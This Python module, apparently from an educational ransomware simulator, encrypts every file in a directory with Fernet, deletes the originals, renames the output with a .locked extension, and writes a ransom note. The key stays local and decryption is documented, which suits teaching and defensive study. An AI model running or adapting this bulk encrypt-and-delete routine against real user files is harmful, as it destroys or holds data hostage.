"""
Encryption module for the Mini Ransomware Simulator.
Handles key generation, file encryption, and ransom note creation.
"""

import json
import logging
from pathlib import Path
from cryptography.fernet import Fernet
from typing import Optional

logger = logging.getLogger(__name__)


class Encrypter:
    """Handles encryption operations."""
    
    def __init__(self, test_files_dir: Path, keys_dir: Path, backup_dir: Optional[Path] = None):
        """
        Initialize the encrypter.
        
        Args:
            test_files_dir: Directory containing files to encrypt
            keys_dir: Directory where encryption keys will be stored
            backup_dir: Optional directory for backups
        """
        self.test_files_dir = test_files_dir
        self.keys_dir = keys_dir
        self.backup_dir = backup_dir
        self.keys_dir.mkdir(parents=True, exist_ok=True)
        if self.backup_dir:
            self.backup_dir.mkdir(parents=True, exist_ok=True)
        self.key = None
        self.cipher = None
    
    def generate_key(self) -> bytes:
        """
        Generate a new AES encryption key using Fernet.
        
        Returns:
            Generated encryption key
        """
        self.key = Fernet.generate_key()
        self.cipher = Fernet(self.key)
        logger.info("Key generated.")
        return self.key
    
    def save_key(self, key: bytes, key_file: Path) -> None:
        """
        Save the encryption key to a JSON file.
        
        Args:
            key: Encryption key to save
            key_file: Path where key will be saved
        """
        key_data = {
            "key": key.decode('utf-8'),
            "description": "Encryption key for Mini Ransomware Simulator (Educational Only)"
        }
        
        with open(key_file, 'w') as f:
            json.dump(key_data, f, indent=2)
        
        logger.info(f"Key saved to {key_file}")
    
    def encrypt_file(self, file_path: Path) -> bool:
        """
        Encrypt a single file.
        
        Args:
            file_path: Path to the file to encrypt
            
        Returns:
            True if encryption succeeded, False otherwise
        """
        try:
            # Read original file
            with open(file_path, 'rb') as f:
                original_data = f.read()
            
            # Encrypt the data
            encrypted_data = self.cipher.encrypt(original_data)
            
            # Write encrypted file with .locked extension
            encrypted_path = file_path.with_suffix(file_path.suffix + '.locked')
            with open(encrypted_path, 'wb') as f:
                f.write(encrypted_data)
            
            # Remove original file
            file_path.unlink()
            
            logger.info(f"Encrypted: {file_path.name} → {encrypted_path.name}")
            return True
            
        except Exception as e:
            logger.error(f"Failed to encrypt {file_path}: {str(e)}")
            return False
    
    def encrypt_directory(self, create_backup: bool = False) -> dict:
        """
        Encrypt all files in the test_files directory.
        
        Args:
            create_backup: If True, create a backup before encryption
            
        Returns:
            Dictionary with encryption statistics
        """
        from utils import scan_files, create_backup as backup_func
        
        # Create backup if requested
        if create_backup and self.backup_dir:
            logger.info("Creating backup before encryption...")
            if backup_func(self.test_files_dir, self.backup_dir, logger):
                logger.info("Backup created successfully")
            else:
                logger.warning("Backup creation failed, but continuing with encryption")
        
        # Generate key if not already generated
        if self.key is None:
            self.generate_key()
        
        # Save key
        key_file = self.keys_dir / "key.json"
        self.save_key(self.key, key_file)
        
        # Scan for files
        files = scan_files(self.test_files_dir)
        logger.info(f"Found {len(files)} file(s) to encrypt")
        
        # Encrypt each file
        success_count = 0
        fail_count = 0
        
        for file_path in files:
            if self.encrypt_file(file_path):
                success_count += 1
            else:
                fail_count += 1
        
        # Create ransom note
        self.create_ransom_note(key_file)
        
        return {
            "total": len(files),
            "success": success_count,
            "failed": fail_count
        }
    
    def create_ransom_note(self, key_file: Path) -> None:
        """
        Create a ransom note with decryption instructions.
        
        Args:
            key_file: Path to the saved encryption key
        """
        ransom_note = f"""
╔═══════════════════════════════════════════════════════════════╗
║                    ⚠️  ENCRYPTION NOTICE  ⚠️                  ║
╚═══════════════════════════════════════════════════════════════╝

Your files have been encrypted by the Mini Ransomware Simulator.

This is a SIMULATION for educational purposes only.

═══════════════════════════════════════════════════════════════

📁 ENCRYPTED FILES:
All files in this directory have been encrypted and renamed with 
a .locked extension.

🔑 DECRYPTION KEY:
Your decryption key has been saved to:
{key_file}

This key is required to decrypt your files.

═══════════════════════════════════════════════════════════════

🔓 HOW TO DECRYPT:

To restore your files, run:

    python simulator.py --decrypt --key {key_file}

Or use the key file directly:

    python simulator.py --decrypt

The simulator will automatically look for the key in the keys/ directory.

═══════════════════════════════════════════════════════════════

⚠️  IMPORTANT NOTES:

1. This is an EDUCATIONAL SIMULATION only.
2. All encryption is REVERSIBLE with the provided key.
3. The key file is stored locally in your project directory.
4. DO NOT delete the key file if you want to decrypt your files.

═══════════════════════════════════════════════════════════════

For more information, visit the project repository or documentation.

"""
        
        ransom_note_path = self.test_files_dir / "README_RECOVER.txt"
        with open(ransom_note_path, 'w') as f:
            f.write(ransom_note)
        
        logger.info(f"Ransom note created: {ransom_note_path}")

